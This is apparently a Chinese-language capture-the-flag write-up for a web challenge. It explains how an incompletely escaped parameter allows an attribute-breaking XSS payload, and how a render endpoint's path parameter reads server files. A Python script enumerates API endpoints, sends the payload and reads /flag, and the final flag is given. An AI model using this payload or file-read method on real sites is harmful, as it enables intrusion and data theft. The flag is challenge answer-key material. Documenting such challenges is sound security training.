# 页影（第25题 Web）

这道题的入口是一个网页，表面上是普通的页面渲染服务，实际上把关键逻辑放在了前端脚本里。

先做常规的信息收集。看首页源码，能发现引用的脚本文件，把它下载下来读。脚本里有一段逻辑在页面加载时执行，处理 URL 参数并拼出请求。

顺着这个请求去试，会发现服务端对某个参数的过滤不严，把参数值直接拼进了模板。试了几个常见字符，尖括号被转义了但引号没有，说明转义不完整。

这时候可以构造闭合当前属性、插入新事件的载荷。因为过滤只处理尖括号，用不带尖括号的形式就能过。

拿到执行权之后的目标是读服务端上的文件。页面里有个接口会返回渲染结果，把路径参数改成想读的文件就能拿到内容。

flag 放在一个常规位置的文本文件里，直接读出来。

参数编码：某些字符需 URL 编码两次才能过中间层检查。响应有长度截断，flag 较长要分段读。

```python
import requests

BASE = "http://target"

s = requests.Session()
r = s.get(BASE + "/")
for m in re.findall(r'src="([^"]+\.js)"', r.text):
    js = s.get(BASE + "/" + m.lstrip("/")).text
    for ep in re.findall(r'["\'](/api/[a-zA-Z0-9_/]+)', js):
        print("endpoint:", ep)

payload = "x' onmouseover='fetch(`/api/render?p=/flag`)' x='"
r = s.get(BASE + "/page", params={"q": payload})
print(r.text)

r = s.get(BASE + "/api/render", params={"p": "/flag"})
print(r.text)
```

flag 值：flag{ebf96167-060d-4910-bd1f-cc63c7b5605f}
